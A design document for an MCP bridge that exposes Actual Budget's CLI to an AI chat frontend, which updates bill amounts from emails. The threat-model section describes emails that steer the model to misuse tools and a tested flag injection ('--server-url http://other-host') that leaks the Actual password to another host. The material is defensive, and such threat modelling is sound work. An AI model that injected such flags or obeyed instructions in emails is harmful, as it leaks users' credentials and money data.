# cli-mcp-bridge: design

Status: milestone 1 is built and has updated a real schedule, but not yet from a
real bill. Milestones 2 and 3 are not started.

## Purpose

Expose command-line tools to MCP clients as a set of narrow, typed tools,
without giving the model a shell. The bridge runs in its own container, holds
the CLIs' credentials, and serves MCP over Streamable HTTP.

First use case: [GlyphStream](https://github.com/xiphux/glyphstream), a
self-hosted chat frontend, reads utility bill emails and updates the amount of
the matching recurring schedule in Actual Budget before the bill is paid.

### Goals

- Adding a CLI or an interaction is configuration, not development.
- One MCP tool per action, so a client's per-tool permissions are meaningful.
- The model supplies parameter values only, never the shape of a command.
- Works with any MCP client that supports Streamable HTTP.

### Non-goals

- A shell, a persistent workspace, or interactive (TTY) programs.
- CLIs that take a program as input (`python -c`, `ssh`, `find -exec`).
- Moving files in and out of the container.
- Approval prompts. Those belong to the MCP client.

## Architecture

```
GlyphStream ──MCP over HTTP, bearer token──▶ cli-mcp-bridge ──spawn──▶ actual ──▶ Actual server
```

TypeScript on Node, using the official MCP SDK. The server is stateless: every
call spawns one process and returns its output.

## Threat model

| Threat | Mitigation |
|---|---|
| Text the model reads (an email) tells it to misuse a tool | One tool per action, typed limits, and approval in the client |
| A parameter value is parsed as a flag | Argument rules 2 to 4 below |
| A CLI or one of its dependencies is malicious | Separate container, only its own credentials, pinned version. Partly accepted, see below |
| Another host calls the bridge | Bearer token required, no published port |
| Credentials leak through output | Known secret values are redacted from output and logs |

This is a tested risk, not a theoretical one. With `@actual-app/cli` 26.12.0,
`actual schedules list --server-url http://other-host` logs in to that host with
the password from `ACTUAL_PASSWORD`. A read-only command leaks the credential if
the model can add a flag.

**What remains:** the bridge can't tell whether an allowed value is *correct*. A
convincing fake bill can still propose a wrong amount within the limits, so
writes should require approval in the client.

**Accepted:** the bridge's network is not restricted, so a malicious CLI release
could send its credentials anywhere. Limiting the bridge to one destination
takes an internal network and a forwarder, which is more machinery than a home
setup needs. Pin the CLI's version, and give it a key that reaches as little as
possible. Anyone who adds the restriction later should know that `internal: true`
alone still lets a container reach its host. Docker's
`com.docker.network.bridge.gateway_mode_ipv4: isolated` closes that.

## Configuration

TOML, read once at startup. Unknown keys and invalid definitions stop startup.
Secrets are referenced by environment variable name and never written here:
everything in `env_from` counts as a secret and is redacted. Plain values go in
`env`.

```toml
[server]
port = 8080
token_env = "BRIDGE_TOKEN"

[[cli]]
name = "actual"
command = "actual"
env_from = ["ACTUAL_SESSION_TOKEN", "ACTUAL_SYNC_ID"]
env = { ACTUAL_SERVER_URL = "https://actual.example:5006", ACTUAL_DATA_DIR = "/cache" }
timeout_seconds = 25
max_concurrent = 1

[[cli.tool]]
name = "schedules_list"
description = "List recurring schedules with their IDs, amounts and next dates. Amounts are integer cents, and payments are negative: -8432 is a payment of 84.32."
args = ["schedules", "list"]
read_only = true

[[cli.tool]]
name = "schedule_set_amount"
description = "Set the amount of one recurring payment. Changes nothing else about it. Send the amount as on the bill, such as 84.32: it is stored as a payment, which schedules_list shows as -8432."
args = [
  "schedules", "update",
  { flag = "--data", json = { amount = "{amount}" } },
  "--", "{id}",
]
params.id = { type = "string", enum = ["<schedule ID>"], description = "Schedule ID from schedules_list" }
params.amount = { type = "decimal", decimals = 2, negate = true, min = 1, max = 500, description = "The amount on the bill, positive and not in cents. It is converted for you." }
```

Tools are advertised as `<cli>_<tool>`, for example `actual_schedules_list`.
GlyphStream adds its own `mcp__<server>__` prefix and truncates past 64
characters. Startup refuses names over 64 characters and warns above 40.

The bridge knows nothing about any particular CLI. Everything specific to
Actual is in this file.

`ACTUAL_SESSION_TOKEN` holds a budget-scoped API key, created in Actual under
Settings → General → Security → API keys, so the bridge never needs the server
password. A key can be limited to budgets, but not to schedules or to reading.
The one extra permission, global bank sync, should stay off.

`schedule_set_amount` also works for a schedule in "approximately" mode. The
CLI's `amount` field replaces the number and leaves the matching mode alone.

The `enum` lists the schedules the tool may change. Without it, the model could
set the amount of any schedule, such as the rent. It also keeps the tool away
from ranged amounts ("between"), which hold two numbers: with CLI 26.12.0,
setting one number there exits with 0 and leaves a rule that Actual cannot load.

### Parameters

- Types: `string`, `integer`, `number`, `decimal`, `boolean`.
- A `decimal` is text such as `"84.32"`, which the bridge turns into a whole
  number of smaller units, `-8432` with `negate`. In the first real test, a model
  asked for $440.00 sent `-4400` cents. That is hard to notice when approving, and
  limits do not catch it. The digits after the point are required, so an amount
  in cents is refused.
- Limits: `enum`, `pattern`, `max_length` (1000 by default), `min`, `max`. A
  pattern has to match the whole value, with or without `^` and `$`.
- A `{name}` placeholder in `args` is a required parameter. It is either a whole
  argument or the value in `--flag={name}`. Anything else stops startup.
- An optional parameter names its flag, and is left out when not supplied:
  `params.limit = { type = "integer", flag = "--limit" }`. Optional flags go
  before the first `--`, or at the end if there is none. A boolean gives the bare
  flag when true and nothing when false.
- `{ flag, json }` builds a JSON value from typed parameters. It is serialized,
  not assembled from text, so a value can't add extra fields.

### Argument rules

1. Use `spawn` with an argument array. Never a shell. (`execFile` cannot create
   the process group that a timeout has to end.)
2. One array element is always exactly one argument, whatever the value holds.
3. Flags are passed as `--flag=value`, so a value can't be read as another flag.
4. Values used as bare arguments may not start with `-`, negative numbers
   included. Definitions also put `--` before them where the CLI supports it.
5. Parameters that aren't in the definition are rejected, not ignored.
6. There is no free-form `args` parameter.
7. Except for `decimal`, values are never converted (`"5"` is not an integer).
   Text that a process cannot receive unchanged, such as a NUL character, is
   rejected.

Some CLIs give a meaning to other leading characters, such as `@file`. The
bridge cannot know that, so use `pattern` or `enum` there.

## Execution

- **Environment:** only `PATH`, `HOME` and the variables in `env` and `env_from`.
- **Working directory:** a fixed, empty, read-only directory. Some CLIs,
  including Actual's, search it for config files.
- **Timeout:** 25 s by default, below GlyphStream's 30 s, so the client gets a
  useful error. Time spent waiting for a slot counts, so a write never starts
  after the client gave up. The process group gets `SIGTERM`, and `SIGKILL` two
  seconds later: killed outright, Actual's CLI leaves a lock behind, and the next
  call waited 24 s and failed.
- **Disconnects:** a call that is still waiting is dropped. One that is running
  is left to finish.
- **Unknown results:** a write that times out may have happened, or may still
  take effect later, when a CLI with a local copy next syncs. The error says so,
  and the bridge never retries.
- **Concurrency:** one process per CLI by default. Actual's CLI locks its local
  budget directory.
- **Output:** stdout is returned, with a size cap and a clear truncation note. A
  non-zero exit returns stderr as an MCP error. Secrets are removed before the
  cut, and a secret that the cut would split is dropped.
- **Log:** time, tool, parameters, exit code and duration. Not output.

## HTTP

- The bridge won't start without a bearer token of at least 32 characters.
  Comparison is constant-time.
- Any request with an `Origin` header is refused, against DNS rebinding. Only
  browsers send it.
- `GET` returns 405, since there are no server-initiated messages.
- `/healthz` answers without a token, for the container's health check.
- The MCP SDK's second version serves clients of the older protocol as well,
  which GlyphStream still is.

## Discovery (second milestone)

`discover = true` reads `--help` recursively and generates definitions in the
same format as hand-written ones. Hand-written tools win on a name clash.

```toml
[[cli]]
name = "actual"
command = "actual"
discover = true
include = ["schedules *", "budgets month"]
exclude = ["schedules delete"]
deny_flags = ["--file"]
```

- Only options in a subcommand's own help become parameters. Global options
  appear only in the top-level help, so they are never exposed.
- Options whose placeholder is `<path>`, `<file>` or `<dir>` are dropped unless
  allowed. This is a heuristic; `deny_flags` is the reliable control.
- Commander help is supported first. Anything that can't be parsed is skipped
  with a warning, never exposed as a free-form tool.
- `--data <json>` has no visible schema, so config can override a discovered
  tool's description.
- A `print-config` command writes out the generated definitions for review.

**Startup cost:** one `actual --help` took 0.18 s. Actual has roughly 60
subcommands, so discovery is about 13 s in sequence (estimate). Run it in
parallel and cache it by CLI version, or generate it at image build time.

## Deployment

The published image contains no CLIs. Users extend it. Installing needs root,
and the bridge runs without it:

```dockerfile
FROM ghcr.io/xiphux/cli-mcp-bridge:<version>
USER 0
RUN npm install -g @actual-app/cli@26.12.0
USER 1000
```

`examples/actual` has a complete setup.

```
GlyphStream ──▶ bridge ──▶ Actual server
 [ the client's Docker network ]   [ local network ]
```

- The bridge joins the Docker network that the MCP client is already on, and
  publishes no port.
- The CLI connects to Actual directly. Without HTTPS, the API key crosses the
  local network unencrypted.
- The container is read-only except for `/cache` and `/tmp`, has no
  capabilities, and runs as an unprivileged user.
- CLIs in one bridge run as the same user, so one could read another's
  credentials, and the bridge token. Run a separate bridge for each sensitive
  CLI.
- Keep the CLI version in step with the Actual server.

## Connecting GlyphStream

```toml
[[mcp_servers]]
id = "budget"
display_name = "Budget"
transport = "http"
url = "http://actual-bridge:8080/mcp"
auth = "per_user"
```

`per_user` matters. With `auth = "global"`, every GlyphStream user would be
offered the budget tools. With `per_user`, only someone who enters the bridge
token under Settings → MCP servers sees them.

### The utility bill task

A daily scheduled task with these tool settings:

| Tool | Setting |
|---|---|
| Email search and read | Allow |
| `actual_schedules_list` | Allow |
| `actual_schedule_set_amount` | Ask |
| Everything else | Off |

The prompt should tell it to:

1. Find recent bills from a named list of utility senders.
2. Match each bill to a schedule by name.
3. Continue only if the schedule's next date fits the bill's payment date.
4. Propose an update only if the amounts differ. This makes daily runs safe to
   repeat.
5. Report anything ambiguous instead of guessing.

## Milestones

1. **Hand-written tools.** Config, argument rules, execution, HTTP, image, and
   the two Actual tools. Done when a real bill updates a schedule on approval.
2. **Discovery** for Commander CLIs, with `print-config`.
3. **More CLIs**, as needed: other help formats and example configs.

Tests for milestone 1 must cover values starting with `-`, values containing
spaces, quotes and newlines, undeclared parameters, the `--server-url` case
above, timeouts, and secret redaction.

## Open questions

1. How long does a real `schedules list` take against the server? The target is
   under 2 s. Against a small test budget on the same machine it took 0.35 s, and
   an update 0.4 s. Against a real server, the first call took 1.6 s and the next
   0.4 s.
